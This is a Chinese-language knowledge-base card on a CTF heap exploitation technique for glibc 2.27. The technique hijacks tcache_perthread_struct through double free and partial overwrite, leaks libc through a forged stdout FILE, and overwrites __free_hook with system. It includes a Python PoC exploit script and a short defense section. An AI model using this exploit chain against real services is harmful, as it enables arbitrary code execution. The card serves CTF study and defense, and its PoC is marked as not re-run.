---
id: binary-pwn-heap-tcache-struct-attack-counts-entries-leakless
title: tcache struct attack：无泄露且分配受限时把 tcache_perthread_struct 本身分配出来，改写 counts 绕过 tcache、劫持 entries 打 stdout 泄 libc 与 free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: tcache-struct-attack-counts-entries-hijack
tags:
- pwn
- heap
- tcache
- tcache-perthread
- tcache-counts
- leakless
- partial-overwrite
- stdout
- free-hook
- uaf
- double-free
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1242
  verified_at: '2026-12-14T10:44:40+08:00'
  notes: 已对照原文与9张截图核对：tcache 结构布局与 0x251 chunk、counts 无符号比较绕过、部分覆盖 fd 低2字节取 tcache 结构体、free 结构体 chunk 进 unsorted bin 踩 main_arena、stdout FSOP 泄 libc、entries 改 free_hook+system 等环节与原文两个案例一致；PoC 为原文脚本整理未复跑；2.27 为题目目标环境 libc 版本而非组件受影响版本；版本边界（2.29 double-free key、2.31 counts 一致性检查、2.32 safe-linking、2.34 移除 hook）与库内既有卡一致；与 counts=7 有 show 泄露卡为不同链
url: /docs/binary/pwn/heap/binary-pwn-heap-tcache-struct-attack-counts-entries-leakless/
draft: false
kb_aliases:
- tcache struct attack
- tcache_perthread_struct 攻击
- 分配 tcache 结构体
- tcache counts 0xff
- 无输出堆题 tcache
- 部分覆盖 tcache fd
- stdout 泄露 libc
- free_hook system
---

## 一句话结论

在没有输出函数、拿不到 heap/libc 地址且 malloc/free 次数受限的堆题里，用 double free/UAF 部分覆盖已释放 chunk 的 fd 低 2 字节指向堆首的 `tcache_perthread_struct`，让两次 malloc 依次返回真实块与该管理结构本身；把 `counts` 全写成 `0xff` 使后续 free 一律绕过 tcache（大块进 unsorted bin、在 tcache 槽位留下 `main_arena` 指针），再部分覆盖 `entries` 指向 `_IO_2_1_stdout_` 伪造 FILE 泄露 libc，最后把 `entries` 改成 `__free_hook` 写入 `/bin/sh` 与 `system` 完成利用。

## 原理

- **tcache_perthread_struct 在堆上**：tcache 初始化时用 `_int_malloc` 分配管理结构，它是堆开头的第一个 chunk（2.27 下 size 0x250/0x251）：前 0x40 字节是 64 个 size class 的 `counts`（每类 1 字节），随后 0x200 字节是 `entries` 指针数组。控制这块内存就等于同时控制所有 size class 的“计数”和“链表头”。
- **两处检查缺口**：`tcache_put`（free 时）只做无符号比较 `counts[tc_idx] < 7`；`counts` 位于可写堆内存，改写后即可让 free 永远跳过 tcache。`tcache_get`（malloc 时）不检查 `counts > 0`，计数可下溢。
- **拿到结构体本身**：double free（free 后指针未清零）或 UAF 改写已释放块的 fd，只覆盖低 2 字节即可指向堆开头的 tcache 结构——堆地址与结构体在同一映射内、高字节相同，因此无需 heap 泄露，只需爆破 4 位（1/16）。连续两次 malloc：第一次返回真实块，第二次返回 tcache 结构，获得对 `counts`/`entries` 的读写。
- **逼出 main_arena 指针**：把 `counts` 全写 `0xff` 后，后续 free 不再进 tcache。让一个大块（realloc 隐式释放的旧块，或 tcache 结构体 chunk 本身）进入 unsorted bin，其 fd/bk 即 `main_arena+96` 一类指针，被写回堆内存/tcache 槽位，供后续部分覆盖定位 libc。
- **无输出泄露**：用 tcache poisoning 把某个 `entries` 槽位部分覆盖到 `_IO_2_1_stdout_`，malloc 返回 stdout 后写 `0xfbad1800` 等字段伪造 FILE，触发输出时带出 libc 指针；这一步同样靠低 2 字节覆盖 + 4 位爆破。
- **收尾**：把 `entries` 槽位改成 `__free_hook`，malloc 返回 hook 地址后写入 `system`，并在相邻位置布置 `/bin/sh\0`，free 时经 hook 执行 `system("/bin/sh")`。
- **版本边界**：依赖 2.27 一类 tcache 无 key 校验、有 `__free_hook` 的环境；2.29 起有 double-free key，2.31 起有 counts/entries 一致性检查，2.32 起有 safe-linking，2.34 起移除 hook，需按版本调整。

## 触发条件

- glibc 2.27 左右（tcache 存在、无 key 校验、`__free_hook` 可用）。
- 存在 double free 或 UAF：free 后指针未清零，且能写已释放块内容。
- 无输出函数或输出不可用于泄露，拿不到 heap/libc/bss 地址。
- malloc 尺寸固定或次数受限，无法常规填满 tcache/制造 unsorted bin。
- 可接受部分覆盖带来的爆破（heap 与 stdout 各约 4 位）。

## 利用步骤

1. 用 double free 让 tcache 链表出现自环，确认可改写已释放块的 fd。
2. 部分覆盖 fd 低 2 字节指向堆首 `tcache_perthread_struct`（爆破 4 位），连续两次 malloc 取得真实块与结构体。
3. 向结构体写入 `counts[0..0x3f]=0xff`，使后续 free 全部绕过 tcache。
4. 制造 unsorted bin：realloc 型题目利用 realloc 先 free 旧块再分割的特性，在 tcache 槽位踩出 `main_arena` 指针；固定 0x40 分配的题目则直接 free 取到的 tcache 结构体 chunk（0x250）本身。
5. 恢复/保留可用的 `counts`，部分覆盖目标 `entries` 槽位到 `_IO_2_1_stdout_`，malloc 返回 stdout 并写伪造 FILE 字段，读回 libc 指针算出基址。
6. 把 `entries` 槽位改成 `__free_hook`，malloc 返回 hook 后写入 `system`，并在可被 free 的地址布置 `/bin/sh\0`，free 触发 `system("/bin/sh")`。

## PoC

```python
# 菜单：1=add(malloc 固定 0x40)，2=delete，3=edit(改指针/内容)
add(b'0'); add(b'2')
delete(0); delete(0)                 # 指针未清零 -> double free，fd 自指

add(p16(0x6010))                     # 部分覆盖 fd 低 2 字节 -> tcache_perthread_struct（爆破 4 位）
add(b'0')
add(b'\xff' * 0x40)                  # counts 全 0xff，后续 free 不进 tcache

delete(3)                            # free tcache 结构体 chunk 本身（0x250）-> unsorted bin，带出 main_arena
add(b'\x01' * 0x40)                  # 恢复 counts，保证后续 tcache 分配
delete(0)

edit(2, p16(0x6760))                 # 部分覆盖 tcache entry 低 2 字节 -> _IO_2_1_stdout_
add(b'0')
add(p64(0xfbad1800) + p64(0) * 3 + b'\xc8')   # 伪造 stdout，读回 libc 指针
libc_base = u64(r(6)) - 0x3eba00

free_hook = libc_base + libc.sym['__free_hook']
system    = libc_base + libc.sym['system']
delete(2)
edit(0, p64(free_hook))              # entries -> __free_hook
add(b'/bin/sh\x00')
add(p64(system))
delete(2)                            # free("/bin/sh") -> system
```

说明：PoC 按原文固定 0x40 尺寸题目的利用脚本整理，`0x6010`/`0x6760` 是 tcache 结构与 stdout 相对堆/映射的低 2 字节偏移，随题目而变；heap 与 stdout 两次部分覆盖各需爆破约 4 位，成功率约 1/256；未复跑。

## 变体与关联

- 变体（realloc 型）：realloc 先 free 旧块再按新尺寸分割，可在 tcache 槽位留下 `main_arena` 指针；把 fd/size 一并改写（如 size 改 0x201）可让旧块进 unsorted bin。
- 变体（固定尺寸型）：程序只允许固定小尺寸分配、无法 free 大块时，直接 free 取到的 tcache 结构体 chunk（0x251）制造 unsorted bin。
- 关联：有 show 泄露、只改单个 size class `counts=7` 的相近场景见 [[binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget]]；其它 tcache 管理结构劫持见 [[binary-pwn-heap-glibc243-tcache-perthread-struct-hijack]]、[[binary-pwn-heap-latest-chunk-only-tcache-perthread-setcontext-orw]]、[[binary-pwn-heap-tcache-stashing-unlink-plus-tcache-perthread-entries]]；无泄露 stdout 泄露见 [[binary-pwn-heap-leakless-mp-tcache-bins-stdout-fsop]]。
- 边界：tcache 有 key/safe-linking/一致性检查或 hook 被移除时，需换成对应版本的绕过或 FSOP/setcontext 收尾。

## 检测与防御

- 代码层：free 后立即置空指针，消除 double free/UAF；对分配尺寸与次数做服务端校验。
- 运行期：监控堆首 `tcache_perthread_struct` 的异常改写（counts > 7、entries 指向堆外）、`__free_hook` 被写入代码地址。
- 版本加固：升级到带 tcache key、counts 一致性检查与 safe-linking 的 glibc，移除 `__free_hook`/`__malloc_hook`。
- 分析侧：看到“无输出 + 固定小尺寸分配 + double free”的堆题，优先检查 tcache 结构体可达性；部分覆盖的爆破点（低 2 字节）要结合堆/映射对齐估算成功率。
